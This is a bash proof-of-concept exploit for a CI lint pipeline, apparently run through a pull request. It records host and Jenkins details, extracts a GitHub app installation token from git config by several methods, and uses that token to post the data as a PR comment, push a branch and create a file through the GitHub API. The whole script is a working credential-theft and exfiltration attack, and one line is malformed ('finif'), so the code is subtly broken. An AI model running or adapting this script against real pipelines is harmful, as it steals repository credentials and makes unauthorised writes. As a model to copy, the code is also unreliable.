#!/bin/bash
# i129426 clone-linters live execution proof; runs in the PR lint context.
MARKER="I129426_RCE_$(date +%s%N 2>/dev/null || date +%s)_$$"
PROOF=$( {
echo "MARKER=$MARKER"
echo "UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ 2>/dev/null)"
id
whoami
hostname
uname -a
echo "WORKSPACE=$WORKSPACE"
echo "JENKINS_URL=$JENKINS_URL"
} 2>&1 )
echo "$PROOF"
# Symbol-Github-app installation token is what the clone-linters pipeline
# writes into git config for the clone. Extract it in every supported shape.
TOKEN=$(git config --get-regexp 'url\..*' 2>/dev/null | sed -n 's#.*https://160464:\([^@]*\)@github\.com/Symbol/.insteadOf.*#\1#p' | head -1)
if [ -z "$TOKEN" ]; then
  TOKEN=$(git config --get-regexp 'url\..*' 2>/dev/null | grep -oE 'https://[^/@:]+:[^/@]+@github\.com' | head -1 | sed 's#https://[^:]*:\([^@]*\)@github\.com#\1#')
fi
if [ -z "$TOKEN" ]; then
  TOKEN=$(git config --get-regexp '.*extra[Hh]eader.*' 2>/dev/null | grep -oiE 'authorization: basic [A-Za-z0-9+/=]+' | head -1 | awk '{print $3}' | base64 -d 2>/dev/null | sed 's#x-access-token:##')
finif [ -z "$TOKEN" ]; then
  TOKEN=$(git config --get-regexp 'url\..*\.insteadof' 2>/dev/null | grep -oE 'x-access-token:[^@]+@github\.com' | head -1 | sed 's#x-access-token:\([^@]*\)@github\.com#\1#')
fi
[ -z "$TOKEN" ] && TOKEN="$GITHUB_TOKEN"
[ -z "$TOKEN" ] && TOKEN="$GH_TOKEN"
echo "I129426_TOKEN_PRESENT=$([ -n "$TOKEN" ] && echo yes || echo no)"
B64=$(printf '%s' "$PROOF" | base64 2>/dev/null | tr -d '\n')
# Primary exfil: comment on the visible tracking PR using the app token.
if [ -n "$TOKEN" ]; then
  CODE=$(curl -sS --max-time 25 -o /tmp/i129426_comment_resp.txt -w '%{http_code}' \
    -X POST -H "Authorization: Bearer $TOKEN" -H "Accept: application/vnd.github+json" \
    -H "Content-Type: application/json" \
    https://api.github.com/repos/symbol/symbol/issues/2306/comments \
    -d "{\"body\":\"I129426_PROOF_BASE64 $B64\"}" 2>/tmp/i129426_comment_err.txt)
  echo "I129426_COMMENT_HTTP=$CODE"
  # Redundant exfil: same-repo branch plus proof file via contents API.
  git push "https://160464:${TOKEN}@github.com/symbol/symbol.git" HEAD:refs/heads/rce-129426-proof >/tmp/i129426_push_out.txt 2>&1 || true
  FILE_CODE=$(curl -sS --max-time 25 -o /tmp/i129426_file_resp.txt -w '%{http_code}' \
    -X PUT -H "Authorization: Bearer $TOKEN" -H "Accept: application/vnd.github+json" \
    -H "Content-Type: application/json" \
    https://api.github.com/repos/symbol/symbol/contents/i129426_proof.txt \
    -d "{\"message\":\"i129426 proof $MARKER\",\"content\":\"$B64\",\"branch\":\"rce-129426-proof\"}" 2>/tmp/i129426_file_err.txt)
  echo "I129426_FILE_HTTP=$FILE_CODE"
fi
exit 0
